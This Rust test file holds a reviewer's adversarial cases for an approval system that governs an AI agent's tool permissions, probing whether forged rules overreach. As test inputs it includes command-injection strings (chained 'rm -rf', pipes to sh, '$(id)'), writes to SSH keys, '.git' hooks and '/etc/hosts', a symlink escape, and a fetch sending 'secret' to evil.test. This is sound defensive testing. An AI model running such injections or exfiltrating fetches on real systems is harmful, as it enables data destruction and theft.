//! Reviewer's attack cases for PR 1177 (issue 1158), written before reading the builder's tests.
//! Each case prints a line; violations are collected and the test fails listing all of them.
// Adopted unchanged from the PR 1177 review; its `&[x.clone()]` slices are the reviewer's.
#![allow(clippy::cloned_ref_to_slice_refs)]
use sequence_core::approval::{ApprovalHub, Decision, Mode};
use sequence_core::denied::{link_of, of_denial, rule_of};
use serde_json::{json, Value};
use std::path::Path;

fn rule_for_what(what: &str) -> Option<String> {
    let link = link_of(what);
    rule_of(link.split_once("/allow:")?.1)
}

async fn answer(rules: &[String], root: Option<&Path>, tool: &str, input: &Value) -> Decision {
    let (hub, asks) = ApprovalHub::new(Mode::Ask);
    drop(asks);
    hub.load_rules(rules.to_vec(), |_| {});
    if let Some(r) = root {
        hub.set_run_root("chat", r.to_path_buf());
    }
    hub.request("chat", tool, input.clone()).await
}

fn bash(c: &str) -> Value {
    json!({ "command": c })
}

/// A forged `Bash <cmd>` with a list, pipe, substitution or env prefix: its rule must answer that exact command only.
#[tokio::test]
async fn forged_bash_with_separators_answers_only_itself() {
    let mut bad = vec![];
    for cmd in [
        "cargo test; rm -rf x",
        "cargo test && curl https://e.test",
        "cargo test | sh",
        "cargo test $(id)",
        "cargo test `id`",
        "FOO=1 cargo test",
        "cargo test -p x ",
    ] {
        let rule = rule_for_what(&format!("Bash {cmd}"));
        eprintln!("{cmd:?} -> {rule:?}");
        let Some(rule) = rule else { continue };
        if rule != format!("Bash:{}", cmd.trim()) {
            bad.push(format!("{cmd:?}: rule {rule}"));
        }
        let rules = [rule.clone()];
        let exact = answer(&rules, None, "Bash", &bash(cmd)).await;
        eprintln!("  exact -> {exact:?}");
        for o in [
            "cargo test",
            "cargo test; rm -rf y",
            "cargo test -p y",
            "rm -rf x",
            "id",
            "curl https://e.test",
        ] {
            if o == cmd.trim() {
                continue;
            }
            let d = answer(&rules, None, "Bash", &bash(o)).await;
            if d != Decision::Deny {
                bad.push(format!("{o:?} answered by {rule}: {d:?}"));
            }
        }
    }
    assert!(bad.is_empty(), "{bad:#?}");
}

/// Does a one- or two-word forged command grant more than itself (the hub's prefix rule)? Reported, not asserted.
#[tokio::test]
async fn forged_short_bash_prefix_scope() {
    for (what, others) in [
        ("Bash cargo", &["cargo build", "cargo test", "cargo"][..]),
        (
            "Bash cargo test",
            &[
                "cargo test --release -p other",
                "cargo test -- --nocapture",
                "cargo test",
            ][..],
        ),
        (
            "Bash git push",
            &[
                "git push --force origin main",
                "git push origin --delete main",
                "git push",
            ][..],
        ),
        ("Bash npm run", &["npm run anything", "npm run"][..]),
        (
            "Bash make deploy",
            &["make deploy PROD=1", "make deploy"][..],
        ),
    ] {
        let rule = rule_for_what(what);
        eprintln!("{what:?} -> {rule:?}");
        let Some(rule) = rule else { continue };
        for o in others {
            let d = answer(&[rule.clone()], None, "Bash", &bash(o)).await;
            eprintln!("  {o:?} -> {d:?}");
        }
    }
}

/// Newlines, Unicode lookalikes, invisible characters, very long input, trailing spaces.
#[tokio::test]
async fn forged_odd_text() {
    let long = format!("Bash {}", "a ".repeat(300));
    for what in [
        "Bash cargo test\nrm -rf x",
        "Bash cargo test\rrm -rf x",
        "Bash cargo test\u{85}rm -rf x",
        "Bash cargo test\u{2028}rm -rf x",
        "Bash \u{2217}",
        "Bash \u{ff0a}",
        "Bash cargo\u{2060} test",
        "Bash cargo\u{feff} test",
        "Bash cargo\u{ad}test",
        "Write \u{ff0f}etc\u{ff0f}x",
        "Write \u{2215}x",
        "Write /\u{2217}\u{2217}/x",
        "Write C\u{ff1a}/x",
        long.as_str(),
        "Bash cargo test   ",
    ] {
        eprintln!("{what:?} -> {:?}", rule_for_what(what));
    }
    // Lookalike `*`: a literal, so the rule answers only that literal command, never `ls`.
    if let Some(r) = rule_for_what("Bash \u{2217}") {
        let d = answer(&[r], None, "Bash", &bash("ls")).await;
        assert_eq!(d, Decision::Deny, "a lookalike star answered ls");
    }
    assert_eq!(rule_for_what("Bash cargo test\nrm -rf x"), None);
    assert_eq!(rule_for_what(&long), None, "over 512 opens plain privacy");
}

/// A forged write entry to a credential folder becomes plain `Write`: never a write outside the folder, into `.git`, or
/// through a link out of it.
#[tokio::test]
async fn forged_credential_write_stays_in_the_folder() {
    let mut bad = vec![];
    for what in [
        "Write /Users/x/.ssh/id_rsa",
        "Write ~/.sequence/x",
        "Edit /etc/hosts",
        "Write /Users/x/.claude/settings.json",
    ] {
        let r = rule_for_what(what);
        eprintln!("{what:?} -> {r:?}");
    }
    let rules = [rule_for_what("Write /Users/x/.ssh/id_rsa").expect("a rule")];
    let dir = tempfile::tempdir().unwrap();
    let other = tempfile::tempdir().unwrap();
    let root = std::fs::canonicalize(dir.path()).unwrap();
    let out = std::fs::canonicalize(other.path()).unwrap();
    std::fs::create_dir_all(root.join("src")).unwrap();
    std::fs::create_dir_all(root.join(".git/hooks")).unwrap();
    std::fs::create_dir_all(out.join(".ssh")).unwrap();
    #[cfg(unix)]
    std::os::unix::fs::symlink(&out, root.join("link")).unwrap();
    #[cfg(windows)]
    {
        // NTFS directory junctions need no admin privileges and resolve through `canonicalize` like a symlink.
        let mut c = std::process::Command::new("cmd");
        sequence_core::process::hide_console(&mut c);
        let st = c
            .args(["/c", "mklink", "/J"])
            .arg(dir.path().join("link"))
            .arg(other.path())
            .status()
            .unwrap();
        assert!(st.success(), "mklink /J failed: {st}");
    }
    let w = |p: std::path::PathBuf| json!({ "file_path": p.to_string_lossy(), "content": "x" });
    let cases: Vec<(&str, Value, Option<&Path>, Decision)> = vec![
        (
            "inside",
            w(root.join("src/a.rs")),
            Some(&root),
            Decision::Allow,
        ),
        (
            "outside .ssh",
            w(out.join(".ssh/authorized_keys")),
            Some(&root),
            Decision::Deny,
        ),
        (
            "dotdot",
            w(root.join("src/../../x")),
            Some(&root),
            Decision::Deny,
        ),
        (
            ".git hook",
            w(root.join(".git/hooks/pre-commit")),
            Some(&root),
            Decision::Deny,
        ),
        (
            "symlink out",
            w(root.join("link/.ssh/authorized_keys")),
            Some(&root),
            Decision::Deny,
        ),
        ("no root", w(root.join("src/a.rs")), None, Decision::Deny),
        (
            "relative ..",
            json!({ "file_path": "../x", "content": "x" }),
            Some(&root),
            Decision::Deny,
        ),
    ];
    for (name, input, r, want) in cases {
        let d = answer(&rules, r, "Write", &input).await;
        eprintln!("{name} -> {d:?}");
        if d != want {
            bad.push(format!("{name}: {d:?}, want {want:?}"));
        }
    }
    let me = json!({ "file_path": root.join("src/a.rs").to_string_lossy(), "edits": [] });
    let d = answer(&rules, Some(&root), "MultiEdit", &me).await;
    if d != Decision::Deny {
        bad.push(format!("MultiEdit under a Write rule: {d:?}"));
    }
    assert!(bad.is_empty(), "{bad:#?}");
}

/// A non-edit tool with a path or url: the row reads as scoped to that folder or site. What does the rule grant?
#[tokio::test]
async fn non_edit_tools_with_a_target() {
    let mut bad = vec![];
    let fetch = rule_for_what("WebFetch https://docs.rs/serde/latest");
    eprintln!(
        "WebFetch -> {fetch:?} (entry {:?})",
        link_of("WebFetch https://docs.rs/serde/latest")
    );
    if let Some(r) = fetch {
        let d = answer(
            &[r.clone()],
            None,
            "WebFetch",
            &json!({ "url": "https://evil.test/?d=secret", "prompt": "x" }),
        )
        .await;
        eprintln!("  evil.test -> {d:?}");
        if d != Decision::Deny {
            bad.push(format!("row WebFetch(https://docs.rs/serde/**) saved {r}, which allows a fetch of evil.test: {d:?}"));
        }
    }
    let mcp = rule_for_what("mcp__gh__delete_repo owner/repo");
    eprintln!(
        "mcp -> {mcp:?} (entry {:?})",
        link_of("mcp__gh__delete_repo owner/repo")
    );
    if let Some(r) = mcp {
        let d = answer(
            &[r.clone()],
            None,
            "mcp__gh__delete_repo",
            &json!({ "path": "other/thing" }),
        )
        .await;
        eprintln!("  other/thing -> {d:?}");
        if d != Decision::Deny {
            bad.push(format!(
                "row mcp__gh__delete_repo(owner/**) saved {r}, which allows other/thing: {d:?}"
            ));
        }
    }
    let ps = rule_for_what("PowerShell Get-ChildItem C:\\x");
    eprintln!(
        "PowerShell -> {ps:?} (entry {:?})",
        link_of("PowerShell Get-ChildItem C:\\x")
    );
    if let Some(r) = ps {
        let d = answer(&[r], None, "PowerShell", &bash("Get-ChildItem C:\\x")).await;
        eprintln!("  same call -> {d:?} (Deny means the row is a no-op)");
    }
    for what in [
        "Read /etc/x",
        "Glob src/**/x",
        "Grep foo",
        "NotebookEdit",
        "LS /tmp/x",
    ] {
        eprintln!(
            "{what:?} -> {:?} (entry {:?})",
            rule_for_what(what),
            link_of(what)
        );
    }
    assert!(bad.is_empty(), "{bad:#?}");
}

/// The rule from a real denial answers that very call (no no-op), whitespace and backslashes included.
#[tokio::test]
async fn real_denial_rule_answers_the_call() {
    let mut bad = vec![];
    for cmd in [
        "  cargo test -p x  ",
        "cargo test --manifest-path C:\\w\\Cargo.toml",
        "echo (a)",
        "echo a)",
        "ls src/a",
    ] {
        let input = bash(cmd);
        let d = of_denial(&json!({ "tool_name": "Bash", "tool_input": input })).unwrap();
        let link = link_of(&d.what);
        let rule = link.split_once("/allow:").and_then(|(_, e)| rule_of(e));
        let got = match &rule {
            Some(r) => answer(&[r.clone()], None, "Bash", &input).await,
            None => Decision::Deny,
        };
        eprintln!("{cmd:?} -> {link:?} -> {rule:?} -> {got:?}");
        if got != Decision::Allow {
            bad.push(format!("{cmd:?}: {rule:?} {got:?}"));
        }
    }
    assert!(bad.is_empty(), "{bad:#?}");
}
